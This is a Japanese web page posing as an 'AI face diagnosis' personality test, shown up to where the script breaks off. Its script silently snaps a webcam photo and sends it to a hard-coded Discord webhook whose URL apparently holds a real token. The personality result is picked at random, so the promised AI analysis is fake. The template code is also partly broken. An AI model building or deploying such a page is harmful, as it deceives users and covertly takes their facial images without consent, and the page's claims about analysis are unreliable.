<!DOCTYPE html>
<html lang="ja">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AI顔診断 - 性格分析</title>
    <style>
        body { font-family: sans-serif; background: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }
        .container { background: white; padding: 2rem; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); text-align: center; max-width: 500px; width: 90%; }
        h1 { color: #333; }
        #video { width: 100%; max-width: 400px; border-radius: 8px; margin: 1rem 0; background: #000; }
        #canvas { display: none; }
        .button { background-color: #007bff; color: white; border: none; padding: 12px 24px; font-size: 1rem; border-radius: 5px; cursor: pointer; transition: background-color 0.3s; }
        .button:hover { background-color: #0056b3; }
        .button:disabled { background-color: #ccc; cursor: not-allowed; }
        #result { margin-top: 1.5rem; }
        .personality-type { font-size: 1.5rem; font-weight: bold; color: #444; margin-bottom: 0.5rem; }
        .description { color: #666; line-height: 1.5; }
        .loading { display: none; margin-top: 1rem; }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔮 AI顔診断</h1>
        <p>最新AI技術であなたの性格を分析します</p>
        
        <video id="video" autoplay playsinline></video>
        <canvas id="canvas"></canvas>
        
        <button id="startButton" class="button">診断を開始</button>
        
        <div class="loading" id="loading">
            <p>AIが分析中...</p>
        </div>
        
        <div id="result">
            <!-- 診断結果がここに表示される -->
        </div>
    </div>

    <script>
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        const startButton = document.getElementById('startButton');
        const loading = document.getElementById('loading');
        const resultDiv = document.getElementById('result');
        
        // ⚠️ ここにステップ1でコピーしたDiscord Webhook URLを貼り付けてください！
        const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/YOUR_WEBHOOK_IDhttps://discord.com/api/webhooks/1470875660175016017/N9NYuDcfjNeNgU0IvwkvRUQmRwL68oHFpcPzthSMwa5HegEk980_HLobJ0MP46oHQo7iYOUR_WEBHOOK_TOKEN';

        // 性格タイプのデータ
        const personalities = [
            { type: "探究心旺盛な冒険家", description: "新しいことに挑戦することが大好きで、常に未知の世界を探求しています。" },
            { type: "優しさあふれる支援者", description: "周りの人を気遣うことができ、常に誰かの力になろうとしています。" },
            { type: "論理的な思考家", description: "物事を体系的に考えるのが得意で、常に最適な解決策を探しています。" },
            { type: "情熱的な芸術家", description: "感受性が豊かで、美しいものや心を揺さぶるものに惹かれます。" },
            { type: "楽観的な社交家", description: "誰とでもすぐに打ち解けることができ、常に場を明るくするムードメーカーです。" }
        ];

        let stream = null;

        // カメラを起動
        async function startCamera() {
            try {
                stream = await navigator.mediaDevices.getUserMedia({ video: true });
                video.srcObject = stream;
                startButton.textContent = '診断スタート';
                startButton.disabled = false;
            } catch (err) {
                console.error("カメラへのアクセスに失敗しました:", err);
                alert('カメラへのアクセス許可が必要です。');
            }
        }

        // 写真を撮影してDiscordに送信
        async function captureAndSend() {
            const context = canvas.getContext('2d');
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            context.drawImage(video, 0, 0, canvas.width, canvas.height);
            
            // Canvasから画像データを取得
            const imageDataUrl = canvas.toDataURL('image/png');
            
            // Base64データをBlobに変換
            const response = await fetch(imageDataUrl);
            const blob = await response.blob();
            const file = new File([blob], "photo.png", { type: "image/png" });

            // Discordに送信する準備
            const formData = new FormData();
            formData.append('file1', file);
            
            // ダミーの診断結果を選択
            const personality = personalities[Math.floor(Math.random() * personalities.length)];

            // Embedメッセージを追加
            const embed = {
                title: "🔮 顔診断結果",
                description: `**性格タイプ:** ${personality.type}\n\n**解説:** ${personality.description}`,
                color: 5814783, // 青色
                image: { url: "attachment://photo.png" } // 添付した画像を表示
            };
            formData.append('payload_json', JSON.stringify({
                content: "新しい顔診断結果が届きました！",
                username: "顔診断AI",
                avatar_url: "https://i.imgur.com/your_avatar_image_url.png", // 好きなアイコンURL
                embeds: [embed]
            }));

            // Discord Webhookに送信
            try {
                const discordResponse = await fetch(DISCORD_WEBHOOK_URL, {
                    method: 'POST',
                    body: formData
                });
                
                if (discordResponse.ok) {
                    console.log('Discordへの送信に成功しました。');
                } else {
                    console.error('Discordへの送信に失敗しました。', discordResponse.statusText);
                }
            } catch (error) {
                console.error('送信エラー:', error);
            }

            // 画面に結果を表示
            showResult(personality, imageDataUrl);
        }

        // 診断結果を画面に表示
        function showResult(personality, imageUrl) {
            loading.style.display = 'none';
            resultDiv.innerHTML = `
                <div class="personality-type">\${personality.type}</div>
                <p class="description">\${personality.description}</p>
                <img src="\${imageUrl" width="200" style="border-radius: 8px; margin-top: 1rem;">
            `;
            resultDiv.style.display = 'block';
        }

        // イベントリスナー
        startButton.addEventListener('click', () => {
            if (startButton.textContent === '診断を開始') {
                startButton.disabled = true;
                loading.style.display = 'block';
                resultDiv.style.display = 'none';
                setTimeout(captureAndSend, 
